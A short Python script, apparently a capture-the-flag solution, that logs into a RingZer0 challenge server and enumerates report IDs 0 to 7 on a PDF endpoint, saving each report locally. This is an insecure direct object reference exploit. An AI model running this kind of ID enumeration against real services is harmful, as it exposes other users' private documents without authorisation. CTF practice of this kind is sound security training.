#!/usr/bin/env python3
from pathlib import Path

import requests

BASE = "http://challenges.ringzer0ctf.com:10326/generate_pdf.php"
HERE = Path(__file__).resolve().parent / "neurosoft_reports"
HERE.mkdir(exist_ok=True)

s = requests.Session()
s.post("http://challenges.ringzer0ctf.com:10326/index.php", data={"username": "1"}, timeout=15)

for i in range(0, 8):
    r = s.get(BASE, params={"report": str(i)}, timeout=15)
    path = HERE / f"report_{i}.pdf"
    path.write_bytes(r.content)
    print(i, r.status_code, r.headers.get("content-type"), len(r.content), path)
